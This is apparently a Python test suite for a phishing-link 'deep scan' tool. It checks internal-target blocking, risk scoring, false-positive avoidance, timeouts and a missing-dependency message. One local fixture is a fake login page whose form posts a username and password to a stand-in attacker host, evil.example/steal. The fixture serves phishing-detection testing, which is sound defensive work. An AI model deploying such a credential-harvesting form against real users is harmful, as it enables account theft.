#!/usr/bin/env python3
"""深度档脚本测试：命中/不误报/内网拦截/超时截断/playwright 缺失提示。"""
import http.server
import json
import os
import socketserver
import subprocess
import sys
import tempfile
import threading
import time
from pathlib import Path

TESTS_DIR = Path(__file__).resolve().parent
SKILL_DIR = TESTS_DIR.parent
SCRIPTS_DIR = SKILL_DIR / "scripts"
sys.path.insert(0, str(SCRIPTS_DIR))

import check_link as cl  # noqa: E402
import deep_scan as ds  # noqa: E402

REQUESTS = []

PAGES = {
    "/phish": ("""<!doctype html><html><head><title>Fake Login</title></head><body>
        <form action="http://evil.example/steal" method="post">
          <input type="text" name="user">
          <input type="password" name="pwd">
        </form></body></html>"""),
    "/normal": ("""<!doctype html><html><head><title>Normal Page</title></head><body>
        <form action="/submit" method="get"><input type="text" name="q"></form>
        </body></html>"""),
    "/form-only": ("""<!doctype html><html><head><title>External Form</title></head><body>
        <form action="http://evil.example/collect" method="post"><input type="text" name="q"></form>
        </body></html>"""),
}


class Handler(http.server.BaseHTTPRequestHandler):
    def log_message(self, fmt, *args):
        pass

    def do_GET(self):
        REQUESTS.append(self.path)
        path = self.path.split("?")[0]
        if path in PAGES:
            body = PAGES[path].encode("utf-8")
            self.send_response(200)
            self.send_header("Content-Type", "text/html; charset=utf-8")
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            self.wfile.write(body)
        else:
            self.send_response(404)
            self.end_headers()


class SlowHandler(http.server.BaseHTTPRequestHandler):
    def log_message(self, fmt, *args):
        pass

    def do_GET(self):
        time.sleep(8)
        try:
            self.send_response(200)
            self.send_header("Content-Type", "text/html")
            self.end_headers()
            self.wfile.write(b"<html><body>slow</body></html>")
        except Exception:
            pass


class ThreadingServer(socketserver.ThreadingMixIn, http.server.HTTPServer):
    daemon_threads = True
    allow_reuse_address = True


def start_server(handler):
    srv = ThreadingServer(("127.0.0.1", 0), handler)
    t = threading.Thread(target=srv.serve_forever, daemon=True)
    t.start()
    return srv, srv.server_address[1]


def main():
    srv, port = start_server(Handler)
    base = "http://127.0.0.1:%d" % port

    # 1) 内网目标：不请求，直接中止
    REQUESTS.clear()
    blocked = ds.scan_deep(base + "/phish", timeout=15)
    assert blocked["status"] == "error" and "内网" in blocked.get("reason", ""), blocked
    assert REQUESTS == [], REQUESTS
    print("PASS 内网目标被拦截且未发出请求")

    # 2) 本地假钓鱼页（仅测试时放行 127.0.0.1）：密码框 + action 指向另一域名 -> 高(3)
    orig = cl._target_is_internal
    cl._target_is_internal = lambda host: False
    try:
        phish = ds.run_deep(base + "/phish", timeout=20)
        deep = phish["checks"]["deep"]
        assert deep["status"] == "ok" and deep["rendered"] is True, deep
        assert deep["password_fields"] == 1, deep
        assert "password" in deep["sensitive_fields"], deep
        assert deep["forms"] and deep["forms"][0]["same_registrable_domain"] is False, deep["forms"]
        assert phish["risk"]["score"] == 3 and phish["risk"]["high_count"] == 1, phish["risk"]
        assert any("高(3)" in h for h in phish["risk"]["hits"]), phish["risk"]
        assert phish["deep"] is True
        print("PASS 假钓鱼页命中高(3):", phish["risk"]["hits"])

        # 3) 普通页：同域表单无密码框 -> 不误报
        normal = ds.run_deep(base + "/normal", timeout=20)
        nd = normal["checks"]["deep"]
        assert nd["status"] == "ok" and nd["password_fields"] == 0, nd
        assert nd["forms"] and nd["forms"][0]["same_registrable_domain"] is True, nd["forms"]
        assert normal["risk"]["score"] == 0 and normal["risk"]["hits"] == [], normal["risk"]
        print("PASS 普通页不误报: score=0")

        # 4) 非注册域表单但无敏感字段 -> 中(2)
        fonly = ds.run_deep(base + "/form-only", timeout=20)
        assert fonly["risk"]["score"] == 2 and fonly["risk"]["high_count"] == 0, fonly["risk"]
        assert any("中(2)" in h for h in fonly["risk"]["hits"]), fonly["risk"]
        print("PASS 仅非注册域表单命中中(2)")

        # 5) 硬超时截断（mock 缩短为 1 秒）
        ssrv, sport = start_server(SlowHandler)
        t0 = time.monotonic()
        slow = ds.run_deep("http://127.0.0.1:%d/" % sport, timeout=1)
        elapsed = time.monotonic() - t0
        sd = slow["checks"]["deep"]
        assert elapsed < 4.5, elapsed
        assert sd["status"] == "error" and "硬上限" in sd.get("reason", ""), sd
        ssrv.shutdown()
        print("PASS 超时截断: elapsed=%.2fs reason=%s" % (elapsed, sd["reason"]))
    finally:
        cl._target_is_internal = orig

    # 6) 未安装 playwright：中文提示 + 退出码 3
    with tempfile.TemporaryDirectory() as td:
        (Path(td) / "playwright.py").write_text("raise ImportError('playwright blocked for test')\n", encoding="utf-8")
        env = dict(os.environ)
        env["PYTHONPATH"] = td + os.pathsep + env.get("PYTHONPATH", "")
        cp = subprocess.run([sys.executable, str(SCRIPTS_DIR / "deep_scan.py"), "https://example.com/", "--yes"],
                            capture_output=True, text=True, env=env, timeout=20)
        assert cp.returncode == 3, (cp.returncode, cp.stdout, cp.stderr)
        assert "深度档需要 playwright：pip install playwright && playwright install chromium" in cp.stdout, cp.stdout
        print("PASS 未装 playwright: exit=3, 中文提示已输出")

    srv.shutdown()
    print("ALL DEEP SCAN TESTS PASSED")


if __name__ == "__main__":
    main()
